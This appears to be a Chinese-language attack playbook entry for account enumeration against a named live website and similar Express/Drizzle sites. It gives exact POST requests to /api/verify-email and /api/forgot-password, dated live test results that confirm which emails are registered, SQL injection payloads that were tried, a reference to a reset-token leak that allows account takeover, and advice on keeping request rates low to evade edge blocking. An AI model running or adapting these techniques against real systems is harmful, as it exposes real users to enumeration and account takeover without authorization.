## 适用条件
Express + Drizzle ORM + Postgres 的 SPA 站点（swapnivo.org/4Cards 实证）；或任意站点存在 /api/verify-email、/api/forgot-password 类端点。无需认证、无需验证码。

## 打法一：verify-email 枚举（最稳，不触发发信）
POST /api/verify-email {"email":"<目标>","code":"000000"}
- 400 "User not found"        → 邮箱从未注册
- 400 "Email already verified" → 邮箱已注册
- 400 "Invalid code"（其他）   → 已注册但未验证
code 任意 6 位均可（实测 000000/123456 都行），逐邮箱单请求即判定。

## 打法二：forgot-password 500 oracle（击穿应用自身的 200 防枚举设计）
POST /api/forgot-password {"email":"<目标>"}
- 200 统一话术 "If an account exists, a reset link has been sent" → 不存在（设计上的防枚举）
- 500 "Failed to process request" → 存在（发信路径损坏抛异常，500 本身即最强存在信号）

## HTTP 实测对（swapnivo.org，2026-11-05，2/2 复测稳定）
1) POST /api/verify-email {"email":"probe_rand_7312@gmail.com","code":"000000"} → HTTP/2 400 {"message":"User not found"}
2) POST /api/verify-email {"email":"qc179388679511773@example.com","code":"123456"} → HTTP/2 400 {"message":"Email already verified"}
3) POST /api/forgot-password {"email":"nonexistent_probe_xyz99@gmail.com"} → HTTP/2 200 {"message":"If an account exists, a reset link has been sent"}
4) POST /api/forgot-password {"email":"qc179388679511773@example.com"} → HTTP/2 500 {"message":"Failed to process request"}
（同一注册邮箱 3 次 500、两个不存在邮箱 2 次 200）

## 坑与负面情报（本靶标实测，别重走）
- reset-password 的 token 参数：Drizzle 参数化查询，SQLi（' OR '1'='1 / admin'--）、类型混淆（数组/对象）、超长串全部统一 400 "Invalid or expired reset link"，零差异 → 无注入、无爆破 oracle。
- 【已修正 2026-11-05】早前推断「服务端发信损坏时 password_reset_token 永不写库」不成立：finding_id=263 实测发信抛 500 后 token 仍先落库（1 小时有效），并会随 /api/signin、/api/auth/user 响应明文回显、可直接改密接管账号 → 详见条目 swapnivo-password-reset-token-response-leak-ato。保留的负面结论：token 值本身不可预测，reset-password 的爆破/注入仍无 oracle。
- signup 若直接置 emailVerified=true，则 verification_code（6 位 OTP）爆破无场景。

## 速率
全程 ≤1 req/3s，高强度请求会触发 Replit 边缘 403/134 拦截层。